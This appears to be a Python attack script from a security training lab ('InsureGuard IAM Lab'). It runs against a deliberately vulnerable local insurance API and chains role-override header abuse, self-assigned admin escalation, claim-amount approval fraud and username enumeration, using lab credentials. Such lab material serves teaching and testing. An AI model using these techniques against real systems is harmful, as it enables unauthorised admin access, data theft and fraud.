# privilege_escalation.py
# Privilege escalation attack tool for InsureGuard IAM Lab
# Chains multiple vulnerabilities: role override → role assignment → admin access
# Day 03 Lab E — Access Control Lab
# MITRE ATLAS: AML.T0045 | OWASP API5: Broken Function Level Auth

import httpx
import json

API_BASE = "http://localhost:8000"


def login(username: str, password: str) -> str | None:
    """Authenticate and return session token."""
    try:
        r = httpx.post(f"{API_BASE}/auth/login",
                       json={"username": username, "password": password}, timeout=10.0)
        if r.status_code == 200:
            return r.json()["session_token"]
        print(f"  [AUTH FAIL] {r.json().get('detail')}")
        return None
    except Exception as e:
        print(f"  [ERROR] {e}")
        return None


def headers(token: str, role_override: str = None) -> dict:
    h = {"Authorization": f"Bearer {token}"}
    if role_override:
        h["X-Role-Override"] = role_override
    return h


# ─────────────────────────────────────────────────────────────────────────────
# Attack Chain 1: Role override → Access admin endpoint
# ─────────────────────────────────────────────────────────────────────────────

def attack_role_override_to_admin(username: str, password: str) -> bool:
    """
    Attack chain:
    1. Authenticate as any user
    2. Use X-Role-Override: admin header
    3. Access /admin/audit which requires admin role
    4. Dump all users, claims, sessions
    """
    print("\n  ── ATTACK CHAIN 1: Role Override Header ──────────────────")
    print(f"  Attacker credentials: {username}")

    token = login(username, password)
    if not token:
        return False
    print(f"  [1] Authenticated. Token: ...{token[-12:]}")

    # Without override
    r = httpx.get(f"{API_BASE}/admin/audit", headers=headers(token), timeout=10.0)
    print(f"  [2] /admin/audit without override: {r.status_code} "
          f"({'BLOCKED' if r.status_code == 403 else 'ALLOWED'})")

    # With admin override
    r2 = httpx.get(f"{API_BASE}/admin/audit", headers=headers(token, "admin"), timeout=10.0)
    print(f"  [3] /admin/audit with X-Role-Override: admin: {r2.status_code} "
          f"({'ADMIN ACCESS GRANTED!' if r2.status_code == 200 else 'BLOCKED'})")

    if r2.status_code == 200:
        data = r2.json()
        print(f"  [4] Extracted: {len(data.get('users',{}))} users, "
              f"{len(data.get('claims',{}))} claims, "
              f"{data.get('active_sessions',0)} active sessions")
        print(f"  [5] User credentials visible:")
        for uid, user in data.get("users", {}).items():
            print(f"      {uid}: {user.get('username'):<18} role={user.get('role'):<12} "
                  f"dept={user.get('department')}")
        return True

    return False


# ─────────────────────────────────────────────────────────────────────────────
# Attack Chain 2: Override → assign real admin role to self
# ─────────────────────────────────────────────────────────────────────────────

def attack_self_role_escalation(username: str, password: str, target_user_id: str) -> bool:
    """
    Attack chain:
    1. Authenticate as low-privilege user
    2. Use X-Role-Override: admin to pass permission check
    3. Call POST /users/{id}/role to permanently assign admin to self
    4. Now have persistent admin without the override header
    """
    print("\n  ── ATTACK CHAIN 2: Persistent Role Escalation ──────────────")
    print(f"  Escalating {username} (user_id={target_user_id}) to admin")

    token = login(username, password)
    if not token:
        return False
    print(f"  [1] Authenticated as {username}")

    # Check current role
    r0 = httpx.get(f"{API_BASE}/users/{target_user_id}", headers=headers(token), timeout=10.0)
    if r0.status_code == 200:
        current_role = r0.json().get("role")
        print(f"  [2] Current role: {current_role}")
    else:
        print(f"  [2] Could not verify current role: {r0.status_code}")

    # Use role override to gain permission to assign roles, then assign admin to self
    r = httpx.post(
        f"{API_BASE}/users/{target_user_id}/role",
        headers=headers(token, "admin"),   # Override to pass permission check
        json={"target_user_id": target_user_id, "new_role": "admin"},
        timeout=10.0,
    )
    escalated = r.status_code == 200
    print(f"  [3] POST /users/{target_user_id}/role with override → admin: "
          f"{r.status_code} {'← ESCALATED!' if escalated else 'BLOCKED'}")

    if escalated:
        print(f"  [4] Role is now persistently 'admin' in the database")

        # Verify persistence — access admin endpoint without override
        token2 = login(username, password)   # Fresh login
        r2 = httpx.get(f"{API_BASE}/admin/audit", headers=headers(token2), timeout=10.0)
        persistent = r2.status_code == 200
        print(f"  [5] Fresh login, no override, /admin/audit: "
              f"{r2.status_code} {'← PERSISTENT ADMIN ACCESS!' if persistent else 'BLOCKED'}")
        return persistent

    return False


# ─────────────────────────────────────────────────────────────────────────────
# Attack Chain 3: Approval fraud — manipulate claim amount then approve
# ─────────────────────────────────────────────────────────────────────────────

def attack_approval_fraud(username: str, password: str, claim_id: str = "CLM-002") -> bool:
    """
    Attack chain (adjuster perspective):
    1. Authenticate as adjuster (limit $10k)
    2. Find a high-value claim
    3. Reduce the amount to below $10k
    4. Approve the claim at the lowered amount
    5. Demonstrates lack of amount validation in approval workflow
    """
    print("\n  ── ATTACK CHAIN 3: Approval Fraud via Amount Manipulation ──────")
    print(f"  Attacker: {username} (adjuster, $10k limit)")
    print(f"  Target: {claim_id}")

    token = login(username, password)
    if not token:
        return False

    h = headers(token)

    # Check original claim
    r0 = httpx.get(f"{API_BASE}/claims/{claim_id}", headers=h, timeout=10.0)
    if r0.status_code == 200:
        orig = r0.json()
        print(f"  [1] Original amount: ${orig.get('amount', 0):,.2f} "
              f"| status: {orig.get('status')}")
    else:
        print(f"  [1] Cannot read claim {claim_id}: {r0.status_code}")
        return False

    # Try direct approval (should fail for amounts > $10k)
    r1 = httpx.post(f"{API_BASE}/claims/{claim_id}/approve", headers=h, timeout=10.0)
    print(f"  [2] Direct approval of ${orig.get('amount',0):,.2f}: "
          f"{r1.status_code} {'BLOCKED ✓' if r1.status_code == 403 else '← SUCCEEDED'}")

    # Manipulate amount
    new_amount = 5000.00
    r2 = httpx.patch(f"{API_BASE}/claims/{claim_id}",
                     headers=h, json={"amount": new_amount}, timeout=10.0)
    print(f"  [3] Reduce amount to ${new_amount:,.2f}: "
          f"{r2.status_code} {'← AMOUNT CHANGED' if r2.status_code == 200 else 'BLOCKED ✓'}")

    if r2.status_code != 200:
        print("  [4] Amount change blocked — attack failed")
        return False

    # Approve at lowered amount
    r3 = httpx.post(f"{API_BASE}/claims/{claim_id}/approve", headers=h, timeout=10.0)
    succeeded = r3.status_code == 200
    print(f"  [4] Approve at ${new_amount:,.2f}: "
          f"{r3.status_code} {'← FRAUD SUCCEEDED! Claim approved below true value' if succeeded else 'BLOCKED'}")

    if succeeded:
        print(f"\n  ⚠ INSURANCE FRAUD: Adjuster approved ${orig.get('amount',0):,.2f} claim "
              f"at ${new_amount:,.2f} — difference of ${orig.get('amount',0)-new_amount:,.2f}")

    return succeeded


# ─────────────────────────────────────────────────────────────────────────────
# Attack Chain 4: Credential enumeration via verbose errors
# ─────────────────────────────────────────────────────────────────────────────

def attack_username_enumeration() -> list:
    """
    The login endpoint returns different errors for invalid username vs invalid password.
    This allows an attacker to enumerate valid usernames.
    """
    print("\n  ── ATTACK CHAIN 4: Username Enumeration via Verbose Errors ─────")

    test_usernames = [
        "alice_chen", "bob_patel", "carol_ross", "dave_kim",
        "nonexistent_user", "admin", "root", "system",
        "john_doe", "eve_admin", "frank_temp",
    ]

    valid_usernames = []
    print(f"  Testing {len(test_usernames)} usernames...")

    for username in test_usernames:
        try:
            r = httpx.post(f"{API_BASE}/auth/login",
                           json={"username": username, "password": "wrongpassword"},
                           timeout=8.0)
            data = r.json()
            detail = data.get("detail", "")

            if "not found" in detail.lower():
                exists = False
                label  = "does not exist"
            elif "incorrect password" in detail.lower() or "password" in detail.lower():
                exists = True
                valid_usernames.append(username)
                label  = "EXISTS ← username confirmed!"
            else:
                exists = False
                label  = detail[:50]

            print(f"  {username:<22}: {r.status_code} | {label}")
        except Exception as e:
            print(f"  {username:<22}: ERROR — {e}")

    print(f"\n  Valid usernames found: {valid_usernames}")
    print(f"  ⚠ USERNAME ENUMERATION: Verbose error messages reveal valid accounts")
    return valid_usernames


# ─────────────────────────────────────────────────────────────────────────────
# Full attack chain runner
# ─────────────────────────────────────────────────────────────────────────────

def run_all_attacks():
    print("\n" + "=" * 65)
    print("  PRIVILEGE ESCALATION ATTACK TOOL — InsureGuard IAM")
    print("  Day 03 — Lab E | MITRE ATLAS: AML.T0045")
    print("=" * 65)

    try:
        r = httpx.get(f"{API_BASE}/health", timeout=5.0)
        print(f"\n  Server: {r.json()}")
    except Exception:
        print(f"\n  [ERROR] Server not reachable at {API_BASE}")
        return

    # Run all attack chains
    r1 = attack_role_override_to_admin("alice_chen", "Claims2024!")
    r2 = attack_self_role_escalation("alice_chen", "Claims2024!", "USR001")
    r3 = attack_approval_fraud("bob_patel", "Adjuster99", "CLM-002")
    r4 = attack_username_enumeration()

    print("\n" + "=" * 65)
    print("  ATTACK RESULTS SUMMARY")
    print("=" * 65)
    print(f"  Chain 1 — Role override to admin   : {'⚠ SUCCEEDED' if r1 else '✓ Blocked'}")
    print(f"  Chain 2 — Persistent role escalation: {'⚠ SUCCEEDED' if r2 else '✓ Blocked'}")
    print(f"  Chain 3 — Approval fraud            : {'⚠ SUCCEEDED' if r3 else '✓ Blocked'}")
    print(f"  Chain 4 — Username enumeration      : {len(r4)} valid usernames found")
    print()
    print(f"  All events logged to: index=ai_security lab=Day03-LabE-AccessControl")
    print("=" * 65)


if __name__ == "__main__":
    run_all_attacks()
